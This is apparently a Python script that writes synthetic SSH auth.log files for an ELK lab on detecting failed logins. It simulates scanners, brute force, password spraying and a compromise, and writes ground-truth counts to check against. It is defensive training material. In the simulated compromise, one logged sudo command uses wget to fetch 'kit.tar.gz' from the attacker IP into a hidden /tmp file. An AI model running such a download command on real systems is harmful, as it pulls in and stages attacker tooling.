#!/usr/bin/env python3
"""
Synthetic SSH auth.log generator for the ELK failed-login lab.

Writes classic syslog-format /var/log/auth.log lines (Ubuntu/Debian style) for
three servers, one file per server:

    logs/bastion-01/auth.log   internet-facing jump host  (gets most attacks)
    logs/web-01/auth.log       web server                 (scanners + spraying)
    logs/db-01/auth.log        internal database server   (internal users only)

HISTORY MODE (default): fills the last 24 hours with
  * normal traffic   - internal admins logging in with keys, sudo, sessions,
                       plus the odd password typo (a realistic false positive)
  * scanners         - ~6 internet IPs trying default usernames all day long
  * brute-force spike- 1 IP, ~400 password guesses for root/admin in ~10 min
  * password spraying- 12 IPs, a few guesses each, same 20-minute window
  * compromise       - 1 IP fails ~60 times, then logs in successfully as 'deploy'
  * noise            - CRON / systemd-logind lines that Logstash must filter out

It also writes logs/ground_truth.json with the exact number of failed logins
per source IP, so we can PROVE that Elasticsearch counted the same thing.

LIVE MODE (--live): keeps appending normal traffic in real time.
  Add --attack-now to inject a fast brute-force burst (default 60 failures in
  ~60 s from one IP) - this is what makes the Kibana alert fire during a demo.

Definition used everywhere in this project:
  ONE failed login == ONE "Failed password ..." or "Failed publickey ..." line.
  ("Invalid user", PAM and disconnect lines belong to the same attempt and are
   parsed, but not counted, to avoid double counting.)

Standard library only - runs on any Python 3.8+.
"""
from __future__ import annotations

import argparse
import json
import random
import sys
import time
from collections import Counter
from datetime import datetime, timedelta, timezone
from pathlib import Path

HOSTS = ["bastion-01", "web-01", "db-01"]

# --- normal users (internal 10.x addresses = office VPN / jump network) ------
ADMINS = {
    "alice":  {"uid": 1001, "ip": "10.0.1.15"},
    "bob":    {"uid": 1002, "ip": "10.0.1.22"},
    "deploy": {"uid": 1003, "ip": "10.0.2.5"},   # CI/CD service account
    "ubuntu": {"uid": 1000, "ip": "10.0.1.30"},
}
SUDO_COMMANDS = [
    "/usr/bin/systemctl restart nginx", "/usr/bin/apt-get update",
    "/usr/bin/journalctl -u ssh", "/usr/bin/tail -n 100 /var/log/syslog",
    "/usr/bin/docker ps", "/usr/bin/systemctl status postgresql",
]

# --- attackers (synthetic; public IPs so GeoIP can place them on a map) ------
BRUTE_FORCE_IP = "185.220.101.47"
COMPROMISE_IP = "103.152.118.20"
SCANNER_IPS = ["61.177.172.140", "218.92.0.107", "45.155.205.233",
               "193.32.162.155", "141.98.11.23", "222.186.30.112"]
SPRAY_IPS = ["5.188.10.176", "91.240.118.172", "159.89.49.60", "167.99.200.47",
             "104.248.135.82", "178.128.226.91", "142.93.97.110", "64.227.120.11",
             "134.209.82.14", "46.101.166.19", "188.166.217.179", "139.59.80.21"]
LIVE_ATTACK_IP = "194.26.29.113"
DICTIONARY = ["admin", "test", "oracle", "postgres", "user", "guest", "ftpuser",
              "pi", "git", "support", "ubnt", "hadoop", "minecraft", "tomcat"]


class AuthLog:
    """Collects (timestamp, host, line) tuples and counts failed logins."""

    def __init__(self, rng: random.Random):
        self.rng = rng
        self.events: list[tuple[datetime, str, str]] = []
        self.failed_by_ip: Counter = Counter()
        self.failed_by_host: Counter = Counter()
        self.success_by_ip: Counter = Counter()
        self.dropped_noise = 0

    # -- low-level helpers -------------------------------------------------
    def pid(self) -> int:
        return self.rng.randint(1000, 65000)

    def port(self) -> int:
        return self.rng.randint(32768, 65535)

    def add(self, ts: datetime, host: str, program: str, msg: str) -> None:
        self.events.append((ts, host, f"{program}: {msg}"))

    # -- building blocks: one SSH attempt ----------------------------------
    def failed_password(self, ts, host, user, ip, *, invalid=False, pid=None, port=None):
        pid, port = pid or self.pid(), port or self.port()
        prog = f"sshd[{pid}]"
        if invalid:
            self.add(ts, host, prog, f"Invalid user {user} from {ip} port {port}")
            self.add(ts, host, prog, f"pam_unix(sshd:auth): check pass; user unknown")
            self.add(ts + timedelta(seconds=2), host, prog,
                     f"Failed password for invalid user {user} from {ip} port {port} ssh2")
        else:
            self.add(ts, host, prog,
                     "pam_unix(sshd:auth): authentication failure; logname= uid=0 euid=0 "
                     f"tty=ssh ruser= rhost={ip}  user={user}")
            self.add(ts + timedelta(seconds=2), host, prog,
                     f"Failed password for {user} from {ip} port {port} ssh2")
        self.failed_by_ip[ip] += 1
        self.failed_by_host[host] += 1
        return pid, port

    def disconnect_preauth(self, ts, host, user, ip, port, pid, invalid=False):
        who = f"invalid user {user}" if invalid else f"authenticating user {user}"
        self.add(ts, host, f"sshd[{pid}]", f"Connection closed by {who} {ip} port {port} [preauth]")

    def successful_login(self, ts, host, user, ip, method="publickey", sudo=None, duration_min=20):
        pid, port = self.pid(), self.port()
        prog = f"sshd[{pid}]"
        if method == "publickey":
            fp = "".join(self.rng.choice("ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/")
                         for _ in range(43))
            self.add(ts, host, prog, f"Accepted publickey for {user} from {ip} port {port} ssh2: ED25519 SHA256:{fp}")
        else:
            self.add(ts, host, prog, f"Accepted password for {user} from {ip} port {port} ssh2")
        uid = ADMINS.get(user, {"uid": 1100})["uid"]
        self.add(ts, host, prog, f"pam_unix(sshd:session): session opened for user {user}(uid={uid}) by (uid=0)")
        # systemd-logind noise: Logstash drops this
        self.add(ts, host, f"systemd-logind[{self.rng.randint(500, 900)}]",
                 f"New session {self.rng.randint(10, 9999)} of user {user}.")
        self.dropped_noise += 1
        if sudo:
            self.add(ts + timedelta(minutes=1), host, "sudo",
                     f"{user:>8} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; COMMAND={sudo}")
        end = ts + timedelta(minutes=duration_min)
        self.add(end, host, prog, f"Received disconnect from {ip} port {port}:11: disconnected by user")
        self.add(end, host, prog, f"pam_unix(sshd:session): session closed for user {user}")
        self.success_by_ip[ip] += 1

    # -- scenarios ---------------------------------------------------------
    def normal_traffic(self, start: datetime, end: datetime):
        """Admins log in more during working hours (08-19 UTC), rarely at night."""
        t = start
        while t < end:
            busy = 8 <= t.hour < 19
            t += timedelta(minutes=self.rng.uniform(4, 12) if busy else self.rng.uniform(25, 60))
            if t >= end:
                break
            user = self.rng.choice(list(ADMINS))
            ip, host = ADMINS[user]["ip"], self.rng.choice(HOSTS)
            # ~8% of the time a human mistypes a password first -> 1 "benign" failure
            if user != "deploy" and self.rng.random() < 0.08:
                self.failed_password(t - timedelta(seconds=20), host, user, ip)
                self.successful_login(t, host, user, ip, method="password",
                                      sudo=self.rng.choice(SUDO_COMMANDS), duration_min=self.rng.randint(5, 60))
            else:
                self.successful_login(t, host, user, ip, method="publickey",
                                      sudo=self.rng.choice(SUDO_COMMANDS) if self.rng.random() < 0.6 else None,
                                      duration_min=self.rng.randint(2, 90))

    def cron_noise(self, start: datetime, end: datetime):
        """Every host runs a cron job every 15 minutes. Pure noise -> dropped by Logstash."""
        for host in HOSTS:
            t = start
            while t < end:
                pid = self.pid()
                self.add(t, host, f"CRON[{pid}]", "pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)")
                self.add(t + timedelta(seconds=1), host, f"CRON[{pid}]", "pam_unix(cron:session): session closed for user root")
                self.dropped_noise += 2
                t += timedelta(minutes=15)

    def scanners(self, start: datetime, end: datetime):
        """Internet background radiation: small bursts of default-username guesses."""
        for ip in SCANNER_IPS:
            t = start + timedelta(minutes=self.rng.uniform(0, 90))
            while t < end:
                host = self.rng.choice(["bastion-01", "bastion-01", "web-01"])
                for _ in range(self.rng.randint(2, 6)):
                    user = self.rng.choice(DICTIONARY + ["root"])
                    invalid = user != "root"
                    pid, port = self.failed_password(t, host, user, ip, invalid=invalid)
                    self.disconnect_preauth(t + timedelta(seconds=3), host, user, ip, port, pid, invalid)
                    t += timedelta(seconds=self.rng.uniform(5, 40))
                t += timedelta(minutes=self.rng.uniform(60, 180))

    def brute_force(self, at: datetime, attempts=400, minutes=10):
        """One IP hammers root/admin. sshd allows 6 tries per connection (MaxAuthTries)."""
        host, t = "bastion-01", at
        step = timedelta(seconds=minutes * 60 / attempts)
        pid, port = self.pid(), self.port()
        for i in range(attempts):
            if i % 6 == 0:
                pid, port = self.pid(), self.port()
            user = "root" if i % 3 else "admin"
            self.failed_password(t, host, user, BRUTE_FORCE_IP, invalid=(user == "admin"), pid=pid, port=port)
            if i % 6 == 5:
                self.add(t, host, f"sshd[{pid}]",
                         f"error: maximum authentication attempts exceeded for {user} from "
                         f"{BRUTE_FORCE_IP} port {port} ssh2 [preauth]")
                self.add(t, host, f"sshd[{pid}]",
                         f"Disconnecting authenticating user {user} {BRUTE_FORCE_IP} port {port}: "
                         f"Too many authentication failures [preauth]")
            t += step

    def password_spray(self, at: datetime, minutes=20):
        """Many IPs, few attempts each, many usernames: stays under per-IP thresholds."""
        users = list(ADMINS) + ["jenkins", "git", "postgres", "backup"]
        for ip in SPRAY_IPS:
            t = at + timedelta(minutes=self.rng.uniform(0, minutes))
            host = self.rng.choice(["bastion-01", "web-01"])
            for _ in range(self.rng.randint(3, 5)):
                user = self.rng.choice(users)
                pid, port = self.failed_password(t, host, user, ip, invalid=user not in ADMINS)
                self.disconnect_preauth(t + timedelta(seconds=2), host, user, ip, port, pid, user not in ADMINS)
                t += timedelta(seconds=self.rng.uniform(20, 90))

    def compromise(self, at: datetime, failures=60):
        """Slow guessing against 'deploy' ... then it works. The scariest pattern."""
        host, t = "bastion-01", at
        for _ in range(failures):
            self.failed_password(t, host, "deploy", COMPROMISE_IP)
            t += timedelta(seconds=self.rng.uniform(30, 60))
        self.successful_login(t, host, "deploy", COMPROMISE_IP, method="password",
                              sudo=f"/usr/bin/wget -q http://{COMPROMISE_IP}/kit.tar.gz -O /tmp/.k",
                              duration_min=12)


# ---------------------------------------------------------------------------
def syslog_ts(ts: datetime) -> str:
    """Classic syslog timestamp: 'Dec  6 09:05:01' (day is space-padded, no year)."""
    return f"{ts:%b} {ts.day:>2} {ts:%H:%M:%S}"


def write_history(out: Path, hours: int, seed: int) -> None:
    rng = random.Random(seed)
    log = AuthLog(rng)
    now = datetime.now(timezone.utc).replace(microsecond=0)
    start = now - timedelta(hours=hours)
    end = now - timedelta(minutes=10)          # keep the last 10 min quiet; live mode owns "now"

    log.normal_traffic(start, end)
    log.cron_noise(start, end)
    log.scanners(start, end)
    log.brute_force(now - timedelta(hours=6, minutes=12))
    log.password_spray(now - timedelta(hours=14, minutes=30))
    log.compromise(now - timedelta(hours=2, minutes=50))

    # Only keep events inside the window (sessions may close after "end").
    events = sorted((e for e in log.events if start <= e[0] <= now - timedelta(minutes=1)),
                    key=lambda e: e[0])

    lines_per_host = Counter()
    for host in HOSTS:
        d = out / host
        d.mkdir(parents=True, exist_ok=True)
        with open(d / "auth.log", "w", encoding="utf-8", newline="\n") as f:
            for ts, h, line in events:
                if h == host:
                    f.write(f"{syslog_ts(ts)} {h} {line}\n")
                    lines_per_host[host] += 1

    total_lines = sum(lines_per_host.values())
    noise = sum(1 for _, _, l in events if l.startswith(("CRON[", "systemd-logind[")))
    truth = {
        "generated_at_utc": now.isoformat(),
        "window_start_utc": start.isoformat(),
        "seed": seed,
        "definition": "one failed login = one 'Failed password'/'Failed publickey' line",
        "total_lines": total_lines,
        "noise_lines_dropped_by_logstash": noise,
        "expected_documents_in_elasticsearch": total_lines - noise,
        "lines_per_host": dict(lines_per_host),
        "total_failed_logins": sum(log.failed_by_ip.values()),
        "failed_logins_by_host": dict(log.failed_by_host),
        "failed_logins_by_ip": dict(log.failed_by_ip.most_common()),
        "successful_logins_from_attacker_ips": {COMPROMISE_IP: log.success_by_ip[COMPROMISE_IP]},
        "scenarios": {
            "brute_force": {"ip": BRUTE_FORCE_IP, "host": "bastion-01",
                            "approx_time_utc": (now - timedelta(hours=6, minutes=12)).isoformat()},
            "password_spray": {"ips": SPRAY_IPS,
                               "approx_time_utc": (now - timedelta(hours=14, minutes=30)).isoformat()},
            "compromise": {"ip": COMPROMISE_IP, "user": "deploy",
                           "approx_time_utc": (now - timedelta(hours=2, minutes=50)).isoformat()},
            "scanners": SCANNER_IPS,
        },
    }
    # Failures that fell outside the window would make the truth file lie - recount from lines.
    recount = Counter()
    for _, _, line in events:
        if "Failed password for" in line or "Failed publickey for" in line:
            recount[line.split(" from ")[1].split(" port ")[0]] += 1
    truth["total_failed_logins"] = sum(recount.values())
    truth["failed_logins_by_ip"] = dict(recount.most_common())
    truth["failed_logins_by_host"] = dict(Counter(
        h for _, h, l in events if "Failed password for" in l or "Failed publickey for" in l))

    (out / "ground_truth.json").write_text(json.dumps(truth, indent=2), encoding="utf-8")
    print(f"Wrote {total_lines} lines for {len(HOSTS)} hosts into {out}/")
    print(f"  failed logins : {truth['total_failed_logins']}")
    print(f"  noise lines   : {noise} (CRON/systemd-logind, should be dropped)")
    print(f"  expected docs : {truth['expected_documents_in_elasticsearch']}")
    print("  top attackers :", ", ".join(f"{ip}={n}" for ip, n in list(recount.most_common(5))))


def live(out: Path, attack_now: bool, attack_count: int, attack_seconds: int, duration: int, seed: int) -> None:
    """Append lines with the CURRENT time so Filebeat ships them immediately."""
    rng = random.Random(seed)
    files = {h: open(out / h / "auth.log", "a", encoding="utf-8", newline="\n") for h in HOSTS}

    def emit(host: str, line: str) -> None:
        files[host].write(f"{syslog_ts(datetime.now(timezone.utc))} {host} {line}\n")
        files[host].flush()

    print(f"LIVE mode: appending to {out}/<host>/auth.log  (Ctrl+C to stop)")
    if attack_now:
        print(f"ATTACK: {attack_count} failed logins from {LIVE_ATTACK_IP} on bastion-01 over ~{attack_seconds}s")
        for i in range(attack_count):
            pid, port = rng.randint(1000, 65000), rng.randint(32768, 65535)
            user = rng.choice(["root", "admin", "ubuntu", "oracle"])
            invalid = user in ("admin", "oracle")
            if invalid:
                emit("bastion-01", f"sshd[{pid}]: Invalid user {user} from {LIVE_ATTACK_IP} port {port}")
                emit("bastion-01", f"sshd[{pid}]: Failed password for invalid user {user} from {LIVE_ATTACK_IP} port {port} ssh2")
            else:
                emit("bastion-01", f"sshd[{pid}]: Failed password for {user} from {LIVE_ATTACK_IP} port {port} ssh2")
            time.sleep(attack_seconds / attack_count)
        print("ATTACK done - the alert should fire within ~1-2 minutes.")

    deadline = time.time() + duration if duration else None
    try:
        while deadline is None or time.time() < deadline:
            user = rng.choice(list(ADMINS))
            host = rng.choice(HOSTS)
            pid, port = rng.randint(1000, 65000), rng.randint(32768, 65535)
            emit(host, f"sshd[{pid}]: Accepted publickey for {user} from {ADMINS[user]['ip']} port {port} ssh2: ED25519 SHA256:live{pid}")
            emit(host, f"sshd[{pid}]: pam_unix(sshd:session): session opened for user {user}(uid={ADMINS[user]['uid']}) by (uid=0)")
            if rng.random() < 0.3:   # an occasional internet scanner
                ip = rng.choice(SCANNER_IPS)
                emit("web-01", f"sshd[{pid + 1}]: Invalid user test from {ip} port {port}")
                emit("web-01", f"sshd[{pid + 1}]: Failed password for invalid user test from {ip} port {port} ssh2")
            time.sleep(rng.uniform(2, 6))
    except KeyboardInterrupt:
        pass
    finally:
        for f in files.values():
            f.close()
    print("LIVE mode stopped.")


def main() -> int:
    p = argparse.ArgumentParser(description="Generate realistic SSH auth.log data for the ELK lab")
    p.add_argument("--out", default=str(Path(__file__).resolve().parent.parent / "logs"),
                   help="output folder (default: <repo>/logs, which Filebeat watches)")
    p.add_argument("--hours", type=int, default=24, help="history window in hours (default 24)")
    p.add_argument("--seed", type=int, default=42, help="random seed -> reproducible data")
    p.add_argument("--live", action="store_true", help="append real-time traffic instead of writing history")
    p.add_argument("--attack-now", action="store_true", help="(live) inject a brute-force burst right now")
    p.add_argument("--attack-count", type=int, default=60, help="(live) failures in the burst (default 60)")
    p.add_argument("--attack-seconds", type=int, default=60, help="(live) burst duration (default 60s)")
    p.add_argument("--duration", type=int, default=0, help="(live) stop after N seconds (0 = run until Ctrl+C)")
    a = p.parse_args()

    out = Path(a.out)
    if a.live:
        if not all((out / h / "auth.log").exists() for h in HOSTS):
            print("Run once without --live first to create the log files.", file=sys.stderr)
            return 1
        live(out, a.attack_now, a.attack_count, a.attack_seconds, a.duration, a.seed + int(time.time()))
    else:
        write_history(out, a.hours, a.seed)
    return 0


if __name__ == "__main__":
    sys.exit(main())
